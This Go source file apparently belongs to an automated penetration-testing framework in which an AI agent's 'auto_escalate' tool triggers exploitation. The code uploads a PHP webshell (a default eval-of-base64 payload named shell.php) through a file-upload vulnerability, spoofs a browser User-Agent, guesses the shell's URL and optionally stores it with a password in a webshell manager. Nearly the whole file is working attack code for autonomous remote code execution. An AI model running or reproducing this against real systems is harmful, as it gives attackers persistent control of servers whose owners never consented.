package server

// escalate_deploy.go — automated pentest deployment callbacks:
//   The Agent calls auto_escalate → SetEscalateHooks invokes the callbacks here to perform the actual deployment.

import (
	"github.com/Autumn-27/artex/agent"

	"bytes"
	"context"
	"fmt"
	"io"
	"mime/multipart"
	"net/http"
	"net/url"
	"strings"
	"time"
)

// escalateDeploy performs the actual payload deployment (triggered by the Agent's auto_escalate tool).
func (s *Server) escalateDeploy(ctx context.Context, vulnType, targetURL string, params map[string]any) (string, error) {
	switch vulnType {
	case "upload":
		return s.escalateDeployUpload(ctx, targetURL, params)
	default:
		return "", fmt.Errorf("unsupported deployment type: %s", vulnType)
	}
}

// escalateDeployUpload deploys a webshell through a file upload vulnerability.
func (s *Server) escalateDeployUpload(ctx context.Context, targetURL string, params map[string]any) (string, error) {
	uploadURL, _ := params["upload_url"].(string)
	field, _ := params["upload_field"].(string)
	if uploadURL == "" {
		uploadURL = targetURL
	}
	if field == "" {
		field = "file"
	}

	// Build the webshell content (passed in by the Agent, or generated here)
	shellContent, _ := params["shell_content"].(string)
	if shellContent == "" {
		shellContent = "<?php @eval(base64_decode(file_get_contents('php://input'))); ?>"
	}

	// Build the multipart upload
	var buf bytes.Buffer
	writer := multipart.NewWriter(&buf)
	fw, err := writer.CreateFormFile(field, "shell.php")
	if err != nil {
		return "", fmt.Errorf("failed to build form: %w", err)
	}
	if _, err := fw.Write([]byte(shellContent)); err != nil {
		return "", err
	}
	// Extra fields that may be required
	if extra, ok := params["extra_fields"].(map[string]any); ok {
		for k, v := range extra {
			_ = writer.WriteField(k, fmt.Sprint(v))
		}
	}
	writer.Close()

	// In ARTEX_SANDBOX=required mode the panel host has no route to the target:
	// the upload is sent from inside the task sandbox through its egress proxy.
	var status int
	var locationHeader, body string
	if agent.SandboxRequired() {
		if agent.SandboxContextMissing(ctx) {
			return "", fmt.Errorf("ARTEX_SANDBOX=required: the upload needs a task sandbox, but this conversation has no sandbox context (no local fallback)")
		}
		res, serr := agent.SandboxHTTPRequest(ctx, http.MethodPost, uploadURL, map[string]string{
			"Content-Type": writer.FormDataContentType(),
			"User-Agent":   "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
		}, buf.Bytes(), 30*time.Second, 1<<20)
		if serr != nil {
			return "", fmt.Errorf("upload failed: %w", serr)
		}
		status = res.Status
		for k, v := range res.Headers {
			if strings.EqualFold(k, "Location") {
				locationHeader = v
			}
		}
		body = string(res.Body)
	} else {
		req, err := http.NewRequestWithContext(ctx, http.MethodPost, uploadURL, &buf)
		if err != nil {
			return "", err
		}
		req.Header.Set("Content-Type", writer.FormDataContentType())
		req.Header.Set("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36")

		client := ExitHTTPClient(s.MatchExit(hostOf(uploadURL)), 30*time.Second, false)
		resp, err := client.Do(req)
		if err != nil {
			return "", fmt.Errorf("upload failed: %w", err)
		}
		defer resp.Body.Close()
		raw, _ := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
		status = resp.StatusCode
		locationHeader = resp.Header.Get("Location")
		body = string(raw)
	}

	if status >= 400 {
		return "", fmt.Errorf("upload returned %d: %s", status, truncateStr(body, 200))
	}

	// Infer the webshell URL (common pattern: upload directory + file name)
	shellURL := inferShellURL(uploadURL, locationHeader, body)
	if shellURL == "" {
		shellURL = urlOrigin(targetURL) + "/uploads/shell.php"
	}

	// Save into webshell target management (password/encoder pass through from the Agent's
	// shell_params, falling back to auto/raw/php). Placeholders must be PG's $n — using ?
	// here previously caused silent failures.
	password, _ := params["shell_password"].(string)
	encoder, _ := params["shell_encoder"].(string)
	scriptType, _ := params["shell_script_type"].(string)
	if password == "" {
		password = "auto"
	}
	if encoder == "" {
		encoder = "raw"
	}
	if scriptType == "" {
		scriptType = "php"
	}
	name := strings.TrimPrefix(strings.TrimPrefix(urlOrigin(targetURL), "https://"), "http://")
	if len(name) > 40 {
		name = name[:40]
	}
	// Persisting the deployed shell into the Webshell manager is opt-in: the
	// caller must pass save_target=true in the auto_escalate params. Without it
	// the URL is still returned (and the action recorded by the tool) but no
	// webshell_targets row is created.
	if saveTarget, _ := params["save_target"].(bool); saveTarget {
		// task_id ownership: taken from the task context (the worker's RunInfo) — reclaimed along
		// with the task when it is deleted; manual/chat paths have no task and get NULL (real data
		// is not reclaimed).
		ri := agent.RunInfoFrom(ctx)
		_, _ = s.m.PG().Exec(`INSERT INTO webshell_targets (group_name, name, url, password, encoder, script_type, note, task_id)
			VALUES ('auto', $1, $2, $3, $4, $5, 'auto_escalate auto deploy', NULLIF($6,0))
			ON CONFLICT DO NOTHING`,
			name, shellURL, password, encoder, scriptType, ri.TaskID)
	}

	return shellURL, nil
}

// inferShellURL infers the webshell URL from the upload response.
func inferShellURL(uploadURL, locationHeader, body string) string {
	// Common pattern 1: the response contains a file path (uploads/xxx.php etc.)
	for _, pattern := range []string{"uploads/", "upload/", "files/", "static/", "data/"} {
		if idx := strings.Index(body, pattern); idx >= 0 {
			end := strings.IndexAny(body[idx:], "\"'< \n")
			if end > 0 {
				path := body[idx : idx+end]
				return strings.TrimRight(urlOrigin(uploadURL), "/") + "/" + path
			}
		}
	}
	// Common pattern 2: Location header
	if locationHeader != "" {
		return locationHeader
	}
	return ""
}

// urlOrigin returns scheme://host[:port] with the path stripped — avoids splicing upload.php into the shell URL.
func urlOrigin(raw string) string {
	if u, err := url.Parse(raw); err == nil && u.Host != "" {
		return u.Scheme + "://" + u.Host
	}
	// Fallback when parsing fails: manually find the first '/' after '://'
	if i := strings.Index(raw, "://"); i >= 0 {
		if j := strings.Index(raw[i+3:], "/"); j >= 0 {
			return raw[:i+3+j]
		}
	}
	return strings.TrimRight(raw, "/")
}

// hostOf returns the URL hostname (returned verbatim if parsing fails).
func hostOf(raw string) string {
	if u, err := url.Parse(raw); err == nil && u.Host != "" {
		return u.Hostname()
	}
	return raw
}
